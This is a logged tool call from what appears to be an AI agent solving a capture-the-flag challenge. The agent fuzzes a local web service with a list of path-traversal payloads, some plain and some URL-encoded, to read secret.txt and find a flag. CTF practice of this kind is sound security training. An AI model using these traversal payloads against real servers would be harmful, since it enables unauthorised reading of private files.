# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"尝试通过静态目录路径穿越读取 secret.txt，获取含 flag{ 的 HTTP 响应","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"keyword":"flag","max-body-size":600,"max-requests":8,"regexp-match":"flag\\{","timeout":10,"url":"http://127.0.0.1:33076{{params(path)}}","variables":{"path":["/static/../secret.txt","/static/%2e%2e/secret.txt","/static/..%2fsecret.txt","/static/....//secret.txt","/static/%2e%2e%2fsecret.txt","/static/cookies/../../secret.txt","/secret.txt","/static/secret.txt"]}},"identifier":"traversal_flag"}
```

